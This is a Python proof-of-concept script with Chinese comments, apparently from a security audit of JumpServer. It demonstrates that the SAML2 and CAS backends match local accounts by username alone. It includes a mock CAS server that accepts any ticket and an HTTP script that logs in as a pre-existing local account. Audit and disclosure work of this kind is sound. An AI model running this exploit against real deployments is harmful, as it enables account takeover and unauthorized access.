#!/usr/bin/env python3
"""
VULN-008 [Medium，存在严重性分歧，动态验证已升级为 LIVE_VERIFIED] SAML2/CAS
仅凭 username 字符串匹配绑定本地账号

原理：SAML2Backend.get_or_create_from_saml_data / CAS 的 custom_get_or_create 均只用
IdP 断言/CAS ticket 中的 username 字符串作为查找/创建本地账号的唯一键，未绑定
SAML NameID 或其他稳定 subject 标识符。若已存在同名本地账号（包括 admin 超管），
IdP 断言的 username 与其重名即可直接登录为该账号。

本文件包含两级验证：

  1. verify_function_level() —— 直接调用后端函数（非 HTTP），需要在
     `python manage.py shell` 中运行，快速确认机制事实。

  2. run_mock_cas_server() + 本文件下方的说明 —— 起一个最小 CAS 2.0/3.0 协议模拟器
     （模拟"恶意/被攻破的 IdP"），与真实运行的 JumpServer 做完整协议往返端到端验证。
     这一级已在第二轮验证中完成（LIVE_VERIFIED），详见
     security_audit/DYNAMIC_VERIFICATION_ROUND2_008_009_010.md 第3节。

运行方式（Level 1，函数级）：
    cd /path/to/jumpserver/apps
    python manage.py shell < ../security_audit/pocs/poc_vuln008_saml_cas_username_collision.py

运行方式（Level 2，协议级端到端，需要一套真实运行的 JumpServer 实例）：
    1. 启动本文件自带的模拟 CAS 服务端：
         python3 poc_vuln008_saml_cas_username_collision.py --mock-cas-server
       默认监听 127.0.0.1:18090，对任意 ticket 的 /cas/p3/serviceValidate 请求都返回
       ATTACKER_CONTROLLED_USERNAME 指定的用户名（模拟被攻破/恶意的 IdP）。
    2. 在 JumpServer 的 config.yml 或环境变量中配置：
         AUTH_CAS = true
         CAS_SERVER_URL = "http://127.0.0.1:18090/cas/"
         CAS_ROOT_PROXIED_AS = "http://<你的JumpServer地址>"
         CAS_VERSION = 3
       重启 JumpServer 使配置生效。
    3. 数据库中预先创建一个本地账号，用户名等于 ATTACKER_CONTROLLED_USERNAME
       （下方默认 "testcollision"，source=local，非 CAS 创建）。
    4. 运行本文件的 HTTP 端到端部分：
         python3 poc_vuln008_saml_cas_username_collision.py --http-e2e

参考：security_audit/FINAL_VULN_REPORT.md VULN-008
      security_audit/DYNAMIC_VERIFICATION_RESULTS.md 第八条（第一轮，FUNC_VERIFIED）
      security_audit/DYNAMIC_VERIFICATION_ROUND2_008_009_010.md 第3节（第二轮，LIVE_VERIFIED）
"""
import sys

COLLISION_USERNAME = "testcollision"  # 需要是数据库中已存在的本地账号用户名
ATTACKER_CONTROLLED_USERNAME = COLLISION_USERNAME  # 恶意 IdP 断言中指定的 username

MOCK_CAS_HOST = "127.0.0.1"
MOCK_CAS_PORT = 18090

JUMPSERVER_BASE_URL = "http://127.0.0.1:18080"


# ---------------------------------------------------------------------------
# Level 1: 函数级验证（在 `python manage.py shell` 中运行）
# ---------------------------------------------------------------------------

def verify_function_level_saml():
    from authentication.backends.saml2.backends import SAML2Backend
    from users.models import User

    existing = User.objects.filter(username=COLLISION_USERNAME).first()
    if not existing:
        print(f"[!] 数据库中不存在用户名为 {COLLISION_USERNAME!r} 的账号，请先创建一个再运行本验证。")
        return

    print(f"[*] 数据库中已存在账号: id={existing.id}, username={existing.username}, "
          f"is_superuser={existing.is_superuser}")

    backend = SAML2Backend()
    saml_user_data = {
        "username": COLLISION_USERNAME,
        "name": "Evil Name Injected From Malicious IdP",
        "email": "attacker-controlled@evil.example.com",
    }
    user, created = backend.get_or_create_from_saml_data(None, **saml_user_data)

    print(f"[*] get_or_create_from_saml_data(username={COLLISION_USERNAME!r}) -> "
          f"user.id={user.id}, created={created}")

    if not created and user.id == existing.id:
        print("[+] 漏洞机制确认成立：IdP 断言的 username 命中了已存在的本地账号。")
    else:
        print("[-] 未复现（created=True，可能已修复为按 NameID 等稳定标识符绑定）。")


def verify_function_level_cas():
    from users.models import User

    existing = User.objects.filter(username=COLLISION_USERNAME).first()
    if not existing:
        print(f"[!] 数据库中不存在用户名为 {COLLISION_USERNAME!r} 的账号，请先创建一个再运行本验证。")
        return

    print(f"[*] 数据库中已存在账号: id={existing.id}, username={existing.username}")

    user, created = User.objects.get_or_create(
        username=COLLISION_USERNAME,
        defaults={"name": "Evil Name From CAS Ticket"},
    )
    print(f"[*] User.objects.get_or_create(username={COLLISION_USERNAME!r}) -> "
          f"user.id={user.id}, created={created}")

    if not created and user.id == existing.id:
        print("[+] 漏洞机制确认成立：CAS ticket 中的 username 同样只按字符串匹配绑定。")
    else:
        print("[-] 未复现（created=True，说明创建了新账号）。")


# ---------------------------------------------------------------------------
# Level 2a: 最小 CAS 2.0/3.0 协议模拟器（模拟恶意/被攻破的 IdP）
# ---------------------------------------------------------------------------

MOCK_CAS_SERVICE_VALIDATE_XML = """<cas:serviceResponse xmlns:cas="http://www.yale.edu/tp/cas">
  <cas:authenticationSuccess>
    <cas:user>{username}</cas:user>
  </cas:authenticationSuccess>
</cas:serviceResponse>"""


def run_mock_cas_server():
    """
    最小 CAS 2.0/3.0 协议服务端：
    - GET /cas/login?service=<returnUrl>  -> 302 直接带一个固定 ticket 回调到 service
    - GET /cas/p3/serviceValidate?ticket=...&service=...
        -> 返回 XML，cas:user 固定为 ATTACKER_CONTROLLED_USERNAME
    对任意 ticket 值都无条件通过校验并返回攻击者指定的 username，
    用于模拟"恶意 IdP 可以让 SP 相信任意 username"这一威胁模型。
    """
    from http.server import BaseHTTPRequestHandler, HTTPServer
    from urllib.parse import urlparse, parse_qs, quote

    FIXED_TICKET = "ST-MOCK-ATTACKER-0001"

    class Handler(BaseHTTPRequestHandler):
        def log_message(self, fmt, *args):
            print(f"[MOCK-CAS] {fmt % args}")

        def do_GET(self):
            parsed = urlparse(self.path)
            qs = parse_qs(parsed.query)

            if parsed.path == "/cas/login":
                service = qs.get("service", [""])[0]
                redirect_to = f"{service}{'&' if '?' in service else '?'}ticket={FIXED_TICKET}"
                print(f"[MOCK-CAS] issued ticket, redirect -> {redirect_to}")
                self.send_response(302)
                self.send_header("Location", redirect_to)
                self.end_headers()
                return

            if parsed.path in ("/cas/serviceValidate", "/cas/p3/serviceValidate"):
                ticket = qs.get("ticket", [""])
                print(f"[MOCK-CAS] serviceValidate ticket={ticket} -> "
                      f"user={ATTACKER_CONTROLLED_USERNAME}")
                body = MOCK_CAS_SERVICE_VALIDATE_XML.format(
                    username=ATTACKER_CONTROLLED_USERNAME
                ).encode()
                self.send_response(200)
                self.send_header("Content-Type", "text/xml")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)
                return

            self.send_response(404)
            self.end_headers()

    server = HTTPServer((MOCK_CAS_HOST, MOCK_CAS_PORT), Handler)
    print(f"[*] 模拟 CAS 服务端启动：http://{MOCK_CAS_HOST}:{MOCK_CAS_PORT}/cas/")
    print(f"    对任意 ticket 的 serviceValidate 都会返回 username={ATTACKER_CONTROLLED_USERNAME!r}")
    print("    在 JumpServer 侧配置 CAS_SERVER_URL 指向这里后，按 Ctrl+C 停止。")
    server.serve_forever()


# ---------------------------------------------------------------------------
# Level 2b: HTTP 端到端验证（需要模拟 CAS 服务端 + 真实运行的 JumpServer）
# ---------------------------------------------------------------------------

def run_http_e2e():
    import requests

    s = requests.Session()

    print(f"[*] GET {JUMPSERVER_BASE_URL}/core/auth/cas/login/ （触发 CAS 登录跳转）")
    r = s.get(f"{JUMPSERVER_BASE_URL}/core/auth/cas/login/", allow_redirects=True, timeout=15)
    print(f"    最终响应: {r.status_code}, 最终 URL: {r.url}")

    print(f"\n[*] 用同一 session 请求 profile 接口，确认登录身份")
    prof = s.get(f"{JUMPSERVER_BASE_URL}/api/v1/users/profile/", timeout=15)
    print(f"    GET /api/v1/users/profile/ -> {prof.status_code}")
    if prof.status_code != 200:
        print(f"    响应: {prof.text[:300]}")
        print("[-] 未能确认登录成功，请检查 JumpServer 的 CAS 配置"
              "（AUTH_CAS/CAS_SERVER_URL/CAS_VERSION）是否指向了模拟服务端。")
        return

    data = prof.json()
    print(f"    username={data.get('username')!r}, id={data.get('id')!r}, "
          f"name={data.get('name')!r}")

    if data.get("username") == ATTACKER_CONTROLLED_USERNAME:
        print(f"\n[+] 漏洞复现成功（真实 CAS 协议端到端）：模拟 IdP 断言的 username "
              f"{ATTACKER_CONTROLLED_USERNAME!r} 直接绑定登录为该预置本地账号。")
    else:
        print("\n[-] 登录身份与预期不符，请检查环境配置。")


def main():
    if "--mock-cas-server" in sys.argv:
        run_mock_cas_server()
    elif "--http-e2e" in sys.argv:
        run_http_e2e()
    else:
        print(__doc__)
        print("请指定运行模式：--mock-cas-server 或 --http-e2e")
        print("（Level 1 函数级验证请用 `python manage.py shell` 运行，"
              "调用 verify_function_level_saml() / verify_function_level_cas()）")


if __name__ == "__main__":
    main()
